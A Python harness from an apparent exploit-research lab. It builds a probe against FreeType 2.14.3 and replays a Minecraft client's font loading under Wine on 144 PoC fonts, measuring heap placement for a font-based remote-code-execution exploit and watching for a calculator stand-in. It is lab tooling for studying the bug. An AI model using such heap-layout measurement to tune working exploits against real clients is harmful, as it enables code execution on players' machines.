#!/usr/bin/env python3
"""Measure where the Wine heap puts the interpreter context and the point buffer of every font face.

Builds ftprobe (ftprobe.c next to this script) against the public headers of FreeType 2.14.3,
replays the FreeType calls of the Minecraft 26.3 client on the 144 fonts of the minecraft2shell
pack through the stock lwjgl-freetype 3.4.3 DLL under Wine, and prints the placement the exploit
needs next to the placement that was measured.

    python3 lab/wine/harness/analyze.py --fonts DIR [--root DIR] [--natives DIR] [--display :97]

--fonts holds deferred-000.ttf .. deferred-143.ttf (unpacked from the PoC pack) and --natives the
freetype.dll that lab/wine/prepare.py verified (default: the lab root of that script). --timing adds
the replay with the delays of the upstream sender, which takes about five minutes.

The exit code is 0 when every replay ran and none of them started the calculator, and 1 otherwise.
"""
import argparse
import atexit
import hashlib
import os
import shutil
import signal
import subprocess
import sys
import tarfile
import time
import urllib.request
from pathlib import Path

HERE = Path(__file__).resolve().parent
FREETYPE_URL = "https://download.savannah.gnu.org/releases/freetype/freetype-2.14.3.tar.xz"
FREETYPE_SHA256 = "36bc4f1cc413335368ee656c42afca65c5a3987e8768cc28cf11ba775e785a5f"
FREETYPE_SHA256_DLL = "fcac5b5a9a8977f1bc76eccea5e71f6c57250ca5ab8605f06906377e91b6e6b7"
RUNS = {
    "stride": ["--stride"],
    "plain": [],
    "default-allocator": ["--default-memory"],
    "churn-before": ["--churn", "200000", "--churn-max", "0x2000"],
    "noise-4-threads": ["--threads", "4", "--churn-max", "0x1000"],
    "noise-16-threads": ["--threads", "16", "--churn-max", "0x400"],
    "faces-from-8-threads": ["--create-threads", "8"],
}
TIMING_RUN = {"upstream-delays": ["--delay-f", "650", "--delay-a", "1200", "--quiet", "15000", "--threads", "4"]}
COLUMNS = ("context_eq_P_plus_0x350", "context_below_P", "context_eq_P_minus_0x360", "points_in_lfh", "context_in_lfh")


def digest(path):
    checksum = hashlib.sha256()
    with open(path, "rb") as source:
        for block in iter(lambda: source.read(1 << 20), b""):
            checksum.update(block)
    return checksum.hexdigest()


def build(root, natives):
    """Compile ftprobe and the calculator stand-in; return the directory that holds ftprobe.exe."""
    compiler = shutil.which("x86_64-w64-mingw32-gcc")
    if not compiler:
        raise SystemExit("x86_64-w64-mingw32-gcc is not installed")
    source, binaries = root / "src", root / "bin"
    headers = source / "freetype-2.14.3" / "include"
    binaries.mkdir(parents=True, exist_ok=True)
    if not (headers / "freetype" / "freetype.h").is_file():
        source.mkdir(parents=True, exist_ok=True)
        archive = source / "freetype-2.14.3.tar.xz"
        if not archive.is_file():
            request = urllib.request.Request(FREETYPE_URL, headers={"User-Agent": "ncs_minacraft_rce-harness/1.0"})
            with urllib.request.urlopen(request, timeout=120) as response, open(archive, "wb") as output:
                shutil.copyfileobj(response, output)
        if digest(archive) != FREETYPE_SHA256:
            raise SystemExit(f"{archive} is not the FreeType 2.14.3 release")
        with tarfile.open(archive) as tar:
            tar.extractall(source, filter="data")
    library = natives / "freetype.dll"
    if not library.is_file() or digest(library) != FREETYPE_SHA256_DLL:
        raise SystemExit(f"{library} is not the stock lwjgl-freetype 3.4.3 DLL (FreeType 2.14.3)")
    shutil.copyfile(library, binaries / "freetype.dll")
    subprocess.run([compiler, "-O2", "-Wall", "-Wextra", "-static", "-std=gnu11", f"-I{headers}", "-o",
                    str(binaries / "ftprobe.exe"), str(HERE / "ftprobe.c")], check=True)
    calculator = root / "wine" / "drive_c" / "windows" / "system32" / "calc.exe"
    if not calculator.is_file():
        subprocess.run([compiler, "-municode", "-mwindows", "-O2", "-static", "-o", str(calculator),
                        str(HERE.parent / "calc.c")], check=True)
    return binaries


def environment(root, display):
    return {**os.environ, "WINEPREFIX": str(root / "wine"), "WINEDEBUG": "-all", "DISPLAY": display,
            "WINEDLLOVERRIDES": "mscoree,mshtml="}


def ensure_prefix(root, display):
    """Wine prefix of the harness; each lab keeps its own."""
    prefix = root / "wine"
    if prefix.is_dir():
        return
    subprocess.run(["wineboot", "--init"], env=environment(root, display), check=False)
    subprocess.run(["wineserver", "-w"], env=environment(root, display), check=False)


def calculators(prefix):
    """PIDs of the calculator stand-in processes that were started in the given Wine prefix."""
    found = []
    for entry in Path("/proc").iterdir():
        if not entry.name.isdigit():
            continue
        try:
            if (entry / "comm").read_text().strip() != "calc.exe":
                continue
            if f"WINEPREFIX={prefix}".encode() in (entry / "environ").read_bytes().split(b"\0"):
                found.append(int(entry.name))
        except OSError:
            continue
    return found


def ensure_display(display):
    command = ["xdotool", "getdisplaygeometry"]
    try:
        subprocess.run(command, env={**os.environ, "DISPLAY": display}, capture_output=True, check=True)
        return
    except (OSError, subprocess.CalledProcessError):
        pass
    if not shutil.which("Xvfb"):
        raise SystemExit("no X display and no Xvfb")
    server = subprocess.Popen(["Xvfb", display, "-screen", "0", "1920x1080x24", "+extension", "GLX", "+render", "-noreset"],
                              stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL, start_new_session=True)
    atexit.register(server.terminate)
    for _ in range(40):
        try:
            subprocess.run(command, env={**os.environ, "DISPLAY": display}, capture_output=True, check=True)
            return
        except (OSError, subprocess.CalledProcessError):
            time.sleep(0.25)
    raise SystemExit(f"Xvfb {display} did not start")


def replay(root, binaries, name, arguments, display):
    """Run one replay; return its exit code and the report lines of the harness."""
    prefix = root / "wine"
    env = environment(root, display)
    logs = root / "logs"
    logs.mkdir(parents=True, exist_ok=True)
    log = "Z:" + str(logs / f"{name}.log").replace("/", "\\")
    try:
        with open(logs / f"{name}.out", "w") as out:
            code = subprocess.run(["wine", "ftprobe.exe", "--log", log, *arguments], cwd=binaries, env=env,
                                  stdout=out, stderr=subprocess.DEVNULL, timeout=1200).returncode
    except subprocess.TimeoutExpired:
        code = "timeout"
    children = calculators(prefix.resolve())
    for pid in children:
        try:
            os.kill(pid, signal.SIGTERM)
        except OSError:
            pass
    text = (logs / f"{name}.out").read_text(errors="replace")
    lines = [line for line in text.splitlines() if line.split(" ")[0].isupper() and not line.startswith("FACE ")]
    return code, len(children), lines


def fields(lines, prefix):
    for line in lines:
        if line.startswith(prefix):
            return dict(part.split("=", 1) for part in line[len(prefix):].split() if "=" in part)
    return {}


def table(results):
    print(f"{'run':22} {'exit':5} {'calc':4} {'C=P+0x350':>10} {'C below P':>10} {'C=P-0x360':>10} "
          f"{'P in LFH':>9} {'C in LFH':>9}  heap")
    for name, code, children, lines in results:
        summary = fields(lines, "SUMMARY ")
        check = fields(lines, "HEAP_CHECK ")
        placement = [summary.get(column, "-") for column in COLUMNS[:3]]
        heap = f"bad {check.get('blocks_bad', '-')}/{check.get('freetype_blocks_live', '-')}"
        if any(line.startswith("UNHANDLED_EXCEPTION") for line in lines):
            heap = "exception " + heap
        print(f"{name:22} {str(code):5} {children:<4} {placement[0]:>10} {placement[1]:>10} {placement[2]:>10} "
              f"{summary.get(COLUMNS[3], '-'):>9} {summary.get(COLUMNS[4], '-'):>9}  {heap}")


def main(argv=None):
    parser = argparse.ArgumentParser(description=__doc__, formatter_class=argparse.RawDescriptionHelpFormatter)
    lab_root = Path.home() / ".cache" / "ncs_minacraft_rce"
    parser.add_argument("--fonts", type=Path, required=True, help="directory with deferred-000.ttf .. deferred-143.ttf")
    parser.add_argument("--root", type=Path, default=lab_root / "harness", help="where the harness keeps its files")
    parser.add_argument("--natives", type=Path, default=lab_root / "deps" / "natives", help="directory with freetype.dll")
    parser.add_argument("--display", default=":97", help="X display for the Wine prefix")
    parser.add_argument("--timing", action="store_true", help="also replay with the delays of the upstream sender")
    parser.add_argument("--only", nargs="+", choices=sorted(RUNS | TIMING_RUN), help="run only these replays")
    args = parser.parse_args(argv)
    for tool in ("wine", "wineboot", "wineserver"):
        if not shutil.which(tool):
            raise SystemExit(f"{tool} is not installed")
    if not all((args.fonts / f"deferred-{face:03d}.ttf").is_file() for face in range(144)):
        raise SystemExit(f"{args.fonts} does not hold the 144 fonts of the PoC pack")
    root = args.root.expanduser().resolve()
    root.mkdir(parents=True, exist_ok=True)
    if not shutil.which("xdotool"):
        raise SystemExit("xdotool is not installed")
    ensure_display(args.display)
    ensure_prefix(root, args.display)
    binaries = build(root, args.natives.expanduser())
    runs = {**RUNS, **TIMING_RUN} if args.timing else RUNS
    results = []
    for name, arguments in runs.items():
        if args.only and name not in args.only:
            continue
        results.append((name, *replay(root, binaries, name, ["--fonts", "Z:" + str(args.fonts.resolve()).replace("/", "\\"), *arguments], args.display)))
    table(results)
    for name, code, children, lines in results:
        for line in lines:
            if line.startswith(("STRIDE", "CALCULATOR_PROCESS", "UNHANDLED_EXCEPTION", "BLOCK_BAD")):
                print(f"[{name}] {line}")
    return 0 if all(code == 0 and not children for _, code, children, _ in results) else 1


if __name__ == "__main__":
    sys.exit(main())
